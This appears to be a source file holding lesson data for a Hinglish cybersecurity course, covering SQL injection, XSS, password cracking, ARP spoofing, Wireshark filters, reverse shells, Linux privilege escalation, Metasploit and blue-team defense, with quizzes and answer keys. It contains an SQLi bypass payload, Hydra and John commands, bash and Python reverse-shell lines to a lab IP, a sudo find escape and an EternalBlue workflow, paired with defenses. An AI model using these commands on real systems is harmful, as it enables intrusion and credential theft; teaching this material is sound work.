import { CourseModule } from '../types';

export const MODULES_PART_2: CourseModule[] = [
  {
    id: 5,
    slug: 'web-exploitation',
    title: 'Web Exploitation: SQLi, XSS & Patching',
    subtitle: 'Auth Bypass, Script Injection aur Parameterized Queries',
    level: 'Intermediate',
    durationLabel: '50 min',
    xpReward: 250,
    summary:
      'Web applications ki sabse famous vulnerabilities — SQL Injection aur Cross-Site Scripting (XSS) — ko safe sandbox mein exploit karo aur turant Secure Patch Mode mein fix compare karo.',
    topics: ['SQL Injection', 'Union & Auth Bypass', 'Reflected vs Stored XSS', 'Prepared Statements'],
    lessons: [
      {
        id: 'm5-l1',
        title: 'SQL Injection (SQLi) Kaise Kaam Karta Hai?',
        durationMin: 20,
        summary: 'Jab user input seedha SQL query string mein concatenate ho jaata hai, data code ban jaata hai.',
        sections: [
          {
            heading: 'Vulnerable String Concatenation vs Prepared Statement',
            body: 'Agar developer user input ko sanitize ya parameterize nahi karta, toh hacker quotes aur boolean logic inject karke login bypass kar sakta hai.',
            codeBlock: {
              label: 'Vulnerable Query Example',
              code: `-- Backend code (DANGEROUS):
SELECT * FROM users WHERE email = '$input' AND password = '$pass';

-- Attacker enters email:  admin@kavach.local' OR '1'='1' --
-- Resulting query:
SELECT * FROM users WHERE email = 'admin@kavach.local' OR '1'='1' -- ' AND password = '...';
-- Result: '1'='1' hamesha TRUE hota hai -> Auth Bypass!`,
            },
            callout: {
              type: 'defense',
              title: 'Permanent Fix',
              text: 'Hamesha Parameterized Queries (Prepared Statements) ya ORM bindings use karo: `WHERE email = ? AND password = ?`. Input ko kabhi query string mein jodo mat.',
            },
          },
        ],
      },
      {
        id: 'm5-l2',
        title: 'Cross-Site Scripting (XSS)',
        durationMin: 15,
        summary: 'Victim ke browser mein attacker ka JavaScript run karwana.',
        sections: [
          {
            heading: 'Reflected, Stored, aur DOM XSS',
            body: 'XSS website ke server ko nahi, uske users ke browser ko target karta hai — session theft, fake login prompts, ya unauthorized actions ke liye.',
            bullets: [
              'Reflected XSS: Malicious script URL query parameter ke through turant response mein reflect hoti hai.',
              'Stored XSS: Payload database mein save hota hai (jaise comment box) aur har visitor ke browser mein run hota hai — sabse dangerous.',
              'DOM XSS: Client-side JavaScript safely escape kiye bina `innerHTML` update karti hai.',
            ],
            codeBlock: {
              label: 'Safe Output Encoding',
              code: `// Bad:   element.innerHTML = userQuery;
// Good:  element.textContent = userQuery;
// Bonus: Content-Security-Policy (CSP) header enable karo!`,
            },
          },
        ],
      },
    ],
    lab: {
      id: 'sqli-xss',
      title: 'SQLi & XSS Dual-Mode Sandbox',
      objective: 'Vulnerable login form ko SQLi se bypass karo, search box mein XSS test karo, aur "Secure Patch" ON karke defense verify karo.',
      difficulty: 'Hands-On',
    },
    quiz: [
      {
        id: 'm5-q1',
        question: 'SQL Injection ko root level par rokne ka sabse reliable fix kaunsa hai?',
        options: [
          'Input length 15 characters karna',
          'Parameterized Queries / Prepared Statements use karna',
          'HTML background dark kar dena',
          'Client-side JavaScript alert lagana',
        ],
        correctIndex: 1,
        explanation: 'Prepared statements SQL code aur user data ko strictly separate rakhte hain.',
      },
      {
        id: 'm5-q2',
        question: 'Payload `\' OR \'1\'=\'1\' --` mein `--` (double dash) ka kya kaam hota hai?',
        options: [
          'Password hash encrypt karna',
          'Baaki ki SQL query (password check) ko comment out kar dena',
          'Table delete karna',
          'Database restart karna',
        ],
        correctIndex: 1,
        explanation: 'SQL comment syntax (`-- ` ya `#`) ke baad wali saari query line database ignore kar deta hai.',
      },
      {
        id: 'm5-q3',
        question: 'Comment section mein save hua `<script>` tag jab har visitor ke browser par chalne lage, toh use kya kehte hain?',
        options: ['Stored XSS', 'ARP Spoofing', 'Port Scanning', 'Blind SQLi'],
        correctIndex: 0,
        explanation: 'Stored (Persistent) XSS database mein store hokar har page loader ko affect karta hai.',
      },
      {
        id: 'm5-q4',
        question: 'Kaunsa HTTP response header XSS execution ko significantly restrict karta hai?',
        options: ['Content-Security-Policy (CSP)', 'X-Powered-By', 'Accept-Language', 'ETag'],
        correctIndex: 0,
        explanation: 'CSP browser ko restrict karta hai ki sirf trusted sources ki scripts hi run hon.',
      },
    ],
  },
  {
    id: 6,
    slug: 'passwords-mitm-wireshark',
    title: 'Password Attacks, MITM, Wireshark & Shells',
    subtitle: 'Hydra, John the Ripper, ARP Spoofing, Packet Sniffing & Netcat',
    level: 'Advanced',
    durationLabel: '60 min',
    xpReward: 300,
    summary:
      'Credentials kaise crack hote hain (online vs offline), Man-in-the-Middle & ARP spoofing kaise traffic intercept karti hai, Wireshark filters se unencrypted secrets kaise pakdein, aur Reverse vs Bind Shells ka farq.',
    topics: ['Hydra & John the Ripper', 'MITM & ARP Spoofing', 'Wireshark Filters', 'Reverse vs Bind Shell'],
    lessons: [
      {
        id: 'm6-l1',
        title: 'Hydra & John the Ripper Commands',
        durationMin: 15,
        summary: 'Online brute-force (Hydra) aur offline hash cracking (John) ka practical difference.',
        sections: [
          {
            heading: 'Online vs Offline Password Attacks',
            body: 'Password cracking do tarike se hoti hai: ya toh live login service par guesses try karo (Hydra — slow, account lockout aur SIEM alert ka risk), ya phir leaked password hash ko apni machine par fast crack karo (John the Ripper / Hashcat).',
            codeBlock: {
              label: 'Hydra & John Essential Commands',
              code: `# 1. Hydra: SSH login par wordlist attack (authorized lab only)
hydra -l arjun -P /usr/share/wordlists/rockyou.txt ssh://10.10.42.15

# 2. Hydra: HTTP POST login form targeting
hydra -l admin -P passwords.txt 10.10.42.15 http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"

# 3. John the Ripper: Offline MD5 hash crack
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# 4. Cracked passwords dekhne ke liye:
john --show hashes.txt`,
            },
            callout: {
              type: 'defense',
              title: 'Defense Against Password Attacks',
              text: 'Rate limiting, account lockout/CAPTCHA, strong MFA, aur Argon2id/bcrypt hashing lagane se Hydra aur John dono practically ineffective ho jaate hain.',
            },
          },
        ],
      },
      {
        id: 'm6-l2',
        title: 'Man-in-the-Middle (MITM) & ARP Spoofing',
        durationMin: 15,
        summary: 'Local LAN par attacker router aur victim ke beech traffic kaise redirect karta hai.',
        sections: [
          {
            heading: 'ARP Protocol Ki Sabse Badi Kamzori',
            body: 'ARP (Address Resolution Protocol) stateless hai — koi bhi machine bina pooche fake reply bhej kar bol sakti hai: "Main router hoon!". Victim apna saara traffic attacker ke through bhejta hai.',
            bullets: [
              'Normal Flow: Victim ↔ Router ↔ Internet',
              'ARP Poisoned Flow: Victim ↔ Attacker (Sniffing!) ↔ Router ↔ Internet',
              'Detect kaise karein: `arp -a` mein agar gateway aur kisi doosre IP ka MAC address same dikhe toh ARP spoofing alert!',
              'Prevention: Dynamic ARP Inspection (DAI) switches par, static ARP entries, aur hamesha HTTPS/TLS + HSTS enforce karo.',
            ],
            codeBlock: {
              label: 'Conceptual ARP Inspection & Forwarding',
              code: `# Attacker packet drop na ho isliye IP forwarding enable karta hai:
echo 1 > /proc/sys/net/ipv4/ip_forward

# Blue Team check: duplicate MAC addresses in ARP cache
arp -a | awk '{print $4}' | sort | uniq -d`,
            },
          },
        ],
      },
      {
        id: 'm6-l3',
        title: 'Packet Sniffing & Wireshark Display Filters',
        durationMin: 15,
        summary: 'Hazaaron noise packets mein se 1 second mein unencrypted login POST request filter karna.',
        sections: [
          {
            heading: 'Must-Know Wireshark Filters',
            body: 'Wireshark mein display filters aapko sirf relevant protocols, IPs, ya ports dikhate hain.',
            codeBlock: {
              label: 'High-Value Wireshark Filters',
              code: `http                               # Sirf unencrypted HTTP traffic
http.request.method == "POST"      # Login forms aur data submissions
ftp                                # Cleartext FTP USER/PASS commands
dns                                # Domain lookup history
arp                                # ARP Spoofing / duplicate IP checks
tcp.port == 80 || tcp.port == 21   # Plaintext web ya FTP ports
ip.src == 192.168.1.24             # Specific victim machine traffic`,
            },
          },
        ],
      },
      {
        id: 'm6-l4',
        title: 'Reverse Shells vs Bind Shells (Netcat)',
        durationMin: 15,
        summary: 'Shell connection kis direction mein jaata hai — aur real pentests mein Reverse Shell kyun jeetta hai.',
        sections: [
          {
            heading: 'Netcat `nc -lvnp 4444` Breakdown',
            body: 'Bind shell mein target machine apna port kholti hai — par firewalls inbound connections block kar dete hain. Reverse shell mein attacker listener lagata hai aur victim bahar connect back karta hai!',
            codeBlock: {
              label: 'Reverse Shell Workflow (Authorized Lab)',
              code: `# Step 1: Apni Kali machine par Netcat listener start karo
nc -lvnp 4444
# -l (listen) | -v (verbose) | -n (no DNS) | -p (port 4444)

# Step 2: Target machine se outbound bash reverse shell connect back
bash -i >& /dev/tcp/10.10.14.3/4444 0>&1

# Alternative (agar bash redirect block ho): Python3 one-liner
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.14.3",4444));...'`,
            },
          },
        ],
      },
    ],
    lab: {
      id: 'wireshark-sniffer',
      title: 'Simulated Wireshark Packet Inspector',
      objective:
        'Live display filters (`http`, `ftp`, `arp`, `http.request.method == "POST"`) use karke captured traffic inspect karo aur unencrypted HTTP login username/password + FTP backup password capture karo.',
      difficulty: 'Challenge',
    },
    quiz: [
      {
        id: 'm6-q1',
        question: 'Netcat command `nc -lvnp 4444` mein `-n` flag ka kya matlab hota hai?',
        options: [
          'Network encrypt karna',
          'DNS hostname lookup skip karna (faster numeric IPs)',
          'New user create karna',
          'Network restart karna',
        ],
        correctIndex: 1,
        explanation: '`-n` numeric-only mode enable karta hai taaki Netcat DNS resolve karne mein time waste na kare.',
      },
      {
        id: 'm6-q2',
        question: 'Real-world firewalls ke peeche Bind Shell ke bajaye Reverse Shell kyun prefer kiya jaata hai?',
        options: [
          'Firewalls usually inbound ports block karte hain, lekin outbound connections allow karte hain',
          'Reverse shell bina IP address ke chalta hai',
          'Bind shell sirf macOS par chalta hai',
          'Reverse shell mein internet nahi chahiye',
        ],
        correctIndex: 0,
        explanation: 'Victim machine attacker ke listener ki taraf outbound connection initiate karti hai, jo inbound firewall block se bach jaata hai.',
      },
      {
        id: 'm6-q3',
        question: 'Wireshark mein sirf unencrypted login form submissions filter karne ke liye kaunsa filter best hai?',
        options: [
          'tls.handshake',
          'http.request.method == "POST"',
          'icmp.type == 8',
          'arp.opcode == 1',
        ],
        correctIndex: 1,
        explanation: 'Login credentials typically HTTP POST requests mein form-urlencoded body ke saath jaate hain.',
      },
      {
        id: 'm6-q4',
        question: 'Offline password hash cracking ke liye Hydra aur John the Ripper mein se kaunsa tool use hota hai?',
        options: ['Hydra', 'John the Ripper', 'Nmap', 'ARP'],
        correctIndex: 1,
        explanation: 'John the Ripper (aur Hashcat) local leaked hashes ko offline crack karte hain; Hydra live login services target karta hai.',
      },
    ],
  },
  {
    id: 7,
    slug: 'privesc-defense-ctf',
    title: 'Post-Exploitation, Privilege Escalation & Defense',
    subtitle: 'Linux PrivEsc, Metasploit Workflow, Malware Basics & Blue Team',
    level: 'Mastery',
    durationLabel: '65 min',
    xpReward: 400,
    summary:
      'Low-privilege shell se root tak pahuncho (`sudo -l`, SUID, Cron), Metasploit workflow samjho, Malware types jaano, aur Blue Team defense (Firewall, IDS/IPS, SIEM) master karke Final Boss CTF solve karo.',
    topics: ['sudo -l & SUID', 'Metasploit Workflow', 'Malware Types', 'Firewalls / IDS / SIEM'],
    lessons: [
      {
        id: 'm7-l1',
        title: 'Linux Privilege Escalation (www-data → root)',
        durationMin: 20,
        summary: 'Shell milna sirf aadhi jeet hai — root privileges tak misconfigurations kaise dhoondhte hain.',
        sections: [
          {
            heading: 'Top 3 Quick Linux PrivEsc Checks',
            body: 'Low-privilege shell milte hi enumeration ke teen mandatory checks run karo:',
            bullets: [
              'Sudo Misconfigurations (`sudo -l`): Agar `NOPASSWD: /usr/bin/find` ya `/usr/bin/vim` mile, toh GTFOBins technique se instant root shell mil jaata hai!',
              'SUID Binaries (`find / -perm -4000 -type f 2>/dev/null`): Root-owned custom binaries jo unintended commands execute karne dete hain.',
              'Writable Cron Jobs (`/etc/crontab`): Agar root ke scheduled script par write permission hai, toh script modify karte hi root code execution ho jaata hai.',
            ],
            codeBlock: {
              label: 'Sudo & SUID Enumeration Commands',
              code: `sudo -l
# Output agar dikhe: (ALL) NOPASSWD: /usr/bin/find
# Escalation:
sudo find . -exec /bin/sh \\; -quit

# SUID binaries list:
find / -perm -4000 -type f 2>/dev/null

# Cron schedules inspect:
cat /etc/crontab && ls -la /etc/cron.*`,
            },
          },
        ],
      },
      {
        id: 'm7-l2',
        title: 'Metasploit Framework Workflow',
        durationMin: 15,
        summary: 'Search → Use → Set Options → Exploit ka standard rhythm.',
        sections: [
          {
            heading: 'Step-by-Step Metasploit Console',
            body: 'Metasploit exploits, payloads, aur auxiliary scanners ko ek consistent interface mein bundle karta hai.',
            codeBlock: {
              label: 'Classic msfconsole Workflow',
              code: `msf6 > search ms17_010
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(...) > show options
msf6 exploit(...) > set RHOSTS 10.10.99.7
msf6 exploit(...) > set LHOST 10.10.14.3
msf6 exploit(...) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(...) > exploit`,
            },
          },
        ],
      },
      {
        id: 'm7-l3',
        title: 'Malware Basics: Trojans, Ransomware & Keyloggers',
        durationMin: 15,
        summary: 'Alag-alag malware families kaise kaam karti hain aur kaise persist karti hain.',
        sections: [
          {
            heading: 'Core Malware Categories',
            body: 'Malware analyze aur defend karne ke liye uske primary behavior ko samajhna zaroori hai:',
            bullets: [
              'Trojan: Legitimate software (cracked app, fake invoice) ban kar user se install karwaya jaata hai aur andar backdoor kholta hai.',
              'Ransomware: Files ko strong hybrid encryption (AES + RSA) se lock karta hai aur decryption key ke liye paise maangta hai.',
              'Keylogger: Keyboard events silently record karke credentials/banking data attacker ke C2 server ko bhejta hai.',
              'Worm: WannaCry jaisa self-propagating malware jo bina user click ke network flaws se spread hota hai.',
            ],
          },
        ],
      },
      {
        id: 'm7-l4',
        title: 'Blue Team Defense: Firewalls, IDS/IPS, SIEM & Patching',
        durationMin: 15,
        summary: 'Sirf todna nahi — system ko real-world attacks se bachana asli pro skill hai.',
        sections: [
          {
            heading: 'Defense-in-Depth Architecture',
            body: 'Ek strong Blue Team multiple layered controls rakhti hai taaki agar ek layer bypass ho toh doosri attack pakad le.',
            bullets: [
              'Firewall (iptables / UFW / WAF): Unnecessary ports block karta hai (least privilege networking).',
              'IDS vs IPS: IDS (Snort/Suricata) alert bhejta hai (detect only), IPS suspicious traffic ko real-time block karta hai.',
              'SIEM (Splunk / Wazuh / Elastic): Saare servers, firewalls aur SSH logs ko ek jagah correlate karke alerts generate karta hai.',
              'Patch Management & Least Privilege: Regular updates + koi bhi app ya user unnecessarily `root` ya `NOPASSWD` sudo par na chale.',
            ],
            codeBlock: {
              label: 'Basic Hardening Commands (Blue Team)',
              code: `ufw default deny incoming
ufw allow 22/tcp
ufw allow 443/tcp
ufw enable
# Regular security updates:
sudo apt update && sudo apt upgrade -y`,
            },
          },
        ],
      },
    ],
    lab: {
      id: 'final-ctf',
      title: 'Mini CTF Final Boss Challenge',
      objective:
        'Live target `10.10.99.7` par Nmap scan karo, web directory discovery se `/dev-console` vulnerability exploit karke shell lo, `sudo -l` misconfiguration abuse karke root bano, aur `FLAG{PRO_HACKER_2027}` capture karo!',
      difficulty: 'Final Boss',
    },
    quiz: [
      {
        id: 'm7-q1',
        question: 'Low-privilege Linux shell milne ke baad kaunsa command batata hai ki aap root privileges ke saath kaunse binaries chala sakte ho?',
        options: ['sudo -l', 'ping localhost', 'ls /tmp', 'whoami --root'],
        correctIndex: 0,
        explanation: '`sudo -l` current user ke allowed sudo commands aur NOPASSWD misconfigurations list karta hai.',
      },
      {
        id: 'm7-q2',
        question: 'Metasploit mein target machine ka IP address set karne ke liye kaunsa option use hota hai?',
        options: ['set TARGET_URL', 'set RHOSTS', 'set MYIP', 'use PORT'],
        correctIndex: 1,
        explanation: 'RHOSTS = Remote Host(s) (target); LHOST = Local Host (aapka Kali listener IP).',
      },
      {
        id: 'm7-q3',
        question: 'IDS aur IPS mein primary difference kya hai?',
        options: [
          'IDS alert generate karta hai (passive); IPS suspicious traffic ko real-time block bhi karta hai (inline)',
          'Dono sirf antivirus scanners hain',
          'IPS sirf Wi-Fi password reset karta hai',
          'IDS files encrypt karta hai',
        ],
        correctIndex: 0,
        explanation: 'Intrusion Detection System sirf detect & alert karta hai; Intrusion Prevention System actively prevent/drop karta hai.',
      },
      {
        id: 'm7-q4',
        question: 'SIEM platform (jaise Wazuh ya Splunk) Blue Team ke liye kyun critical hai?',
        options: [
          'Saare servers, firewalls aur apps ke logs centralize karke attack patterns aur anomalies detect karne ke liye',
          'Wordlists generate karne ke liye',
          'Website CSS optimize karne ke liye',
          'VPN bypass karne ke liye',
        ],
        correctIndex: 0,
        explanation: 'SIEM distributed logs correlate karke multi-step attacks (brute-force → shell → sudo) ko pakadta hai.',
      },
      {
        id: 'm7-q5',
        question: 'Agar `sudo -l` mein `(ALL) NOPASSWD: /usr/bin/find` dikhe, toh sabse sahi remediation (fix) kya hai?',
        options: [
          'Unnecessary NOPASSWD sudo entry remove karke strict least-privilege rule lagana',
          'Server ko reboot karke chhod dena',
          'Sirf SSH banner change kar dena',
          'Root password ko "root123" rakh dena',
        ],
        correctIndex: 0,
        explanation: 'Find jaise binaries shell escape allow karti hain — unnecessary NOPASSWD sudo rule hatana hi asli fix hai.',
      },
    ],
  },
];
